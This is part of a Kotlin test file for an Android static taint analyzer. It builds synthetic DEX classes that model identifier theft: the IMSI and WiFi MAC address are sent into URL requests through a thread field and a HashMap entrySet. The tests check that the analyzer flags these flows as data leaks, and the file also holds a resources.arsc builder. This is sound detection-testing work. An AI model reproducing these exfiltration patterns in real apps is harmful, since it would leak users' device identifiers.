                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 16, ImmutableTypeReference("Ljava/io/DataOutputStream;")),
                            ImmutableInstruction22x(Opcode.MOVE_OBJECT_FROM16, 0, 16),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 3, 0, 0, 0, dosInit),
                            ImmutableInstruction22x(Opcode.MOVE_OBJECT_FROM16, 4, 16),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 2, 0, 0, 0, dosWriteUtf),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val findings = runDeepAnalyzer(buildDexClasses(helperCls, recvCls))
        assertThat(findings.map { "${it.sourceMethod}:${it.category}" }.distinct()).containsExactly(
            "sendHighRegAliasForm:SENSITIVE_DATA_LEAK",
            "uploadFieldList:SENSITIVE_DATA_LEAK",
            "sendViaHighRegDataOutputStream:SENSITIVE_DATA_LEAK"
        )
    }

    @Test
    fun `LocalHeapTaintEngine escapes Thread subclass receiver fields on Thread start and tracks Map entrySet with key sensitivity`() {
        val threadInit = ImmutableMethodReference("Ljava/lang/Thread;", "<init>", emptyList(), "V")
        val threadStart = ImmutableMethodReference("Ljava/lang/Thread;", "start", emptyList(), "V")
        val getSubId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getSubscriberId", emptyList(), "Ljava/lang/String;")
        val getMac = ImmutableMethodReference("Landroid/net/wifi/WifiInfo;", "getMacAddress", emptyList(), "Ljava/lang/String;")
        val urlInit = ImmutableMethodReference("Ljava/net/URL;", "<init>", listOf("Ljava/lang/String;"), "V")
        val urlOpenStream = ImmutableMethodReference("Ljava/net/URL;", "openStream", emptyList(), "Ljava/io/InputStream;")
        val mapInit = ImmutableMethodReference("Ljava/util/HashMap;", "<init>", emptyList(), "V")
        val mapPut = ImmutableMethodReference("Ljava/util/Map;", "put", listOf("Ljava/lang/Object;", "Ljava/lang/Object;"), "Ljava/lang/Object;")
        val mapGet = ImmutableMethodReference("Ljava/util/Map;", "get", listOf("Ljava/lang/Object;"), "Ljava/lang/Object;")
        val mapEntrySet = ImmutableMethodReference("Ljava/util/Map;", "entrySet", emptyList(), "Ljava/util/Set;")
        val setIter = ImmutableMethodReference("Ljava/util/Set;", "iterator", emptyList(), "Ljava/util/Iterator;")
        val iterNext = ImmutableMethodReference("Ljava/util/Iterator;", "next", emptyList(), "Ljava/lang/Object;")
        val entryGetVal = ImmutableMethodReference("Ljava/util/Map\$Entry;", "getValue", emptyList(), "Ljava/lang/Object;")

        val imsiField = ImmutableFieldReference("Lcom/test/ExfilThread;", "val\$imsi", "Ljava/lang/String;")
        val exfilThreadInit = ImmutableMethodReference("Lcom/test/ExfilThread;", "<init>", listOf("Ljava/lang/String;"), "V")

        val threadCls = ImmutableClassDef(
            "Lcom/test/ExfilThread;", AccessFlags.PUBLIC.value, "Ljava/lang/Thread;", null, null, null,
            listOf(ImmutableField("Lcom/test/ExfilThread;", "val\$imsi", "Ljava/lang/String;", AccessFlags.FINAL.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/ExfilThread;", "<init>",
                    listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        2, // v0=this, v1=imsi
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, threadInit),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 1, 0, imsiField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/ExfilThread;", "run", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3, // v0, v1 locals, v2=this
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 2, imsiField),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/net/URL;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, urlInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, urlOpenStream),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val actCls = ImmutableClassDef(
            "Lcom/test/ThreadAndMapAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                // 1. new ExfilThread(tm.getSubscriberId()).start() via Ljava/lang/Thread;->start()V
                ImmutableMethod(
                    "Lcom/test/ThreadAndMapAct;", "launchExfilThread",
                    listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4, // v0, v1 locals, v2=this, v3=tm
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getSubId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Lcom/test/ExfilThread;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, exfilThreadInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, threadStart),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 2. WifiInfo.getMacAddress() -> map.put("mac", mac) -> map.entrySet().iterator().next().getValue() -> URL.openStream()
                ImmutableMethod(
                    "Lcom/test/ThreadAndMapAct;", "exfilViaMapEntrySet",
                    listOf(ImmutableMethodParameter("Landroid/net/wifi/WifiInfo;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6, // v0..v3 locals, v4=this, v5=wifi
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 5, 0, 0, 0, 0, getMac),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/util/HashMap;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, mapInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("mac")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 1, 2, 0, 0, 0, mapPut),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 1, 1, 0, 0, 0, 0, mapEntrySet),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 1, 2, 0, 0, 0, 0, setIter),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 1, 2, 0, 0, 0, 0, iterNext),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 1, 2, 0, 0, 0, 0, entryGetVal),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljava/net/URL;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 3, 2, 0, 0, 0, urlInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, urlOpenStream),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 3. Negative precision check: map.put("mac", mac); map.put("safe", "https://ok.test"); map.get("safe") -> CLEAN
                ImmutableMethod(
                    "Lcom/test/ThreadAndMapAct;", "safeMapKey",
                    listOf(ImmutableMethodParameter("Landroid/net/wifi/WifiInfo;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6, // v0..v3 locals, v4=this, v5=wifi
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 5, 0, 0, 0, 0, getMac),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/util/HashMap;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, mapInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("mac")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 1, 2, 0, 0, 0, mapPut),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("safe")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("https://ok.test")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 1, 2, 3, 0, 0, mapPut),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 1, 2, 0, 0, 0, mapGet),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljava/net/URL;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 3, 2, 0, 0, 0, urlInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, urlOpenStream),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val findings = runDeepAnalyzer(buildDexClasses(threadCls, actCls))
        assertThat(findings.map { "${it.sourceClass}:${it.sourceMethod}:${it.category}" }.distinct()).containsExactly(
            "Lcom/test/ExfilThread;:run:SENSITIVE_DATA_LEAK",
            "Lcom/test/ThreadAndMapAct;:exfilViaMapEntrySet:SENSITIVE_DATA_LEAK"
        )
    }

    // ==================== Synthetic resources.arsc builder ====================

    private data class EntrySpec(
        val entryIndex: Int,
        val keyIndex: Int,
        val dataType: Int,
        val data: Int,
        val compact: Boolean = false
    )

    private data class TypeSpec(
        val typeId: Int,
        val flags: Int,
        val language: String,
        val entries: List<EntrySpec>
    )

    private fun buildSyntheticArsc(
        globalStrings: List<String>,
        typeNames: List<String>,
        keyNames: List<String>,
        types: List<TypeSpec>
    ): ByteArray {
        val globalPool = buildStringPoolChunk(globalStrings)
        val typePool = buildStringPoolChunk(typeNames)
        val keyPool = buildStringPoolChunk(keyNames)
        val typeChunks = types.map { buildTypeChunk(it) }

        val pkgHeaderSize = 288
        val pkgBody = ByteArrayOutputStream().apply {
            write(typePool)
            write(keyPool)
            for (tc in typeChunks) write(tc)
        }.toByteArray()
        val pkgTotalSize = pkgHeaderSize + pkgBody.size

        val pkgBuf = ByteBuffer.allocate(pkgTotalSize).order(ByteOrder.LITTLE_ENDIAN).apply {
            putShort(0x0200) // RES_TABLE_PACKAGE_TYPE
            putShort(pkgHeaderSize.toShort())
            putInt(pkgTotalSize)
            putInt(0x7f) // package id
            // 128 UTF-16LE chars (256 bytes) package name
            val nameBytes = ByteArray(256)
            "com.example.test".forEachIndexed { idx, c ->
                nameBytes[idx * 2] = c.code.toByte()
            }
            put(nameBytes)
            putInt(pkgHeaderSize) // typeStrings offset from package start
            putInt(typeNames.size) // lastPublicType
            putInt(pkgHeaderSize + typePool.size) // keyStrings offset from package start
            putInt(keyNames.size) // lastPublicKey
            putInt(0) // typeIdOffset
            put(pkgBody)
        }.array()

        val tableHeaderSize = 12
        val tableTotalSize = tableHeaderSize + globalPool.size + pkgBuf.size
        return ByteBuffer.allocate(tableTotalSize).order(ByteOrder.LITTLE_ENDIAN).apply {
            putShort(0x0002) // RES_TABLE_TYPE
            putShort(tableHeaderSize.toShort())
            putInt(tableTotalSize)
            putInt(1) // packageCount
            put(globalPool)
            put(pkgBuf)
        }.array()
    }

    private fun buildStringPoolChunk(strings: List<String>): ByteArray {
        val offsets = IntArray(strings.size)
        val strData = ByteArrayOutputStream()
        for ((idx, s) in strings.withIndex()) {
            offsets[idx] = strData.size()
            val utf8 = s.toByteArray(Charsets.UTF_8)
            strData.write(s.length)
            strData.write(utf8.size)
            strData.write(utf8)
            strData.write(0)
        }
        while (strData.size() % 4 != 0) strData.write(0)
        val strBytes = strData.toByteArray()

        val headerSize = 28
        val stringsStart = headerSize + strings.size * 4
        val chunkSize = stringsStart + strBytes.size

        return ByteBuffer.allocate(chunkSize).order(ByteOrder.LITTLE_ENDIAN).apply {
            putShort(0x0001) // RES_STRING_POOL_TYPE
            putShort(headerSize.toShort())
            putInt(chunkSize)
            putInt(strings.size)
            putInt(0) // styleCount
            putInt(0x00000100) // UTF-8 flag
            putInt(stringsStart)
            putInt(0) // stylesStart
            for (off in offsets) putInt(off)
            put(strBytes)
        }.array()
    }

    private fun buildTypeChunk(spec: TypeSpec): ByteArray {
        val isSparse = (spec.flags and 0x01) != 0
        val isOffset16 = (spec.flags and 0x02) != 0
        val entryCount = if (isSparse) {
            spec.entries.size
        } else {
            (spec.entries.maxOfOrNull { it.entryIndex } ?: -1) + 1
        }

        val entriesStream = ByteArrayOutputStream()
        val entryOffsets = mutableMapOf<Int, Int>()
        for (e in spec.entries) {
            while (entriesStream.size() % 4 != 0) entriesStream.write(0)
            entryOffsets[e.entryIndex] = entriesStream.size()
            if (e.compact) {
                val buf = ByteBuffer.allocate(8).order(ByteOrder.LITTLE_ENDIAN).apply {
                    putShort(e.keyIndex.toShort())
                    putShort((0x0008 or ((e.dataType and 0xff) shl 8)).toShort())
                    putInt(e.data)
                }.array()
                entriesStream.write(buf)
            } else {
                val buf = ByteBuffer.allocate(16).order(ByteOrder.LITTLE_ENDIAN).apply {
                    putShort(8) // entry header size
                    putShort(0) // flags
                    putInt(e.keyIndex)
                    putShort(8) // Res_value size
                    put(0) // res0
                    put(e.dataType.toByte())
                    putInt(e.data)
                }.array()
                entriesStream.write(buf)
            }
        }
        val entryBytes = entriesStream.toByteArray()

        val offsetTable = ByteArrayOutputStream()
        if (isSparse) {
            val bb = ByteBuffer.allocate(spec.entries.size * 4).order(ByteOrder.LITTLE_ENDIAN)
            for (e in spec.entries) {
                bb.putShort(e.entryIndex.toShort())
                bb.putShort((entryOffsets[e.entryIndex]!! / 4).toShort())
            }
            offsetTable.write(bb.array())
        } else if (isOffset16) {
            val bb = ByteBuffer.allocate(entryCount * 2).order(ByteOrder.LITTLE_ENDIAN)
            for (idx in 0 until entryCount) {
                val off = entryOffsets[idx]
                bb.putShort(if (off == null) 0xFFFF.toShort() else (off / 4).toShort())
            }
            offsetTable.write(bb.array())
            while (offsetTable.size() % 4 != 0) offsetTable.write(0)
        } else {
            val bb = ByteBuffer.allocate(entryCount * 4).order(ByteOrder.LITTLE_ENDIAN)
            for (idx in 0 until entryCount) {
                val off = entryOffsets[idx]
                bb.putInt(off ?: -1)
            }
            offsetTable.write(bb.array())
        }
        val offsetBytes = offsetTable.toByteArray()

        val configSize = 64
        val headerSize = 20 + configSize
        val entriesStart = headerSize + offsetBytes.size
        val chunkSize = entriesStart + entryBytes.size

        return ByteBuffer.allocate(chunkSize).order(ByteOrder.LITTLE_ENDIAN).apply {
            putShort(0x0201) // RES_TABLE_TYPE_TYPE
            putShort(headerSize.toShort())
            putInt(chunkSize)
            put(spec.typeId.toByte())
            put(spec.flags.toByte())
            putShort(0) // reserved
            putInt(entryCount)
            putInt(entriesStart)
            // ResTable_config (64 bytes): size at +0, language[2] at +8..+9
            val cfg = ByteArray(configSize)
            ByteBuffer.wrap(cfg).order(ByteOrder.LITTLE_ENDIAN).putInt(0, configSize)
            if (spec.language.length == 2) {
                cfg[8] = spec.language[0].code.toByte()
                cfg[9] = spec.language[1].code.toByte()
            }
            put(cfg)
            put(offsetBytes)
            put(entryBytes)
        }.array()
    }

    companion object {
        private const val TYPE_REFERENCE = 0x01
        private const val TYPE_STRING = 0x03
    }
}
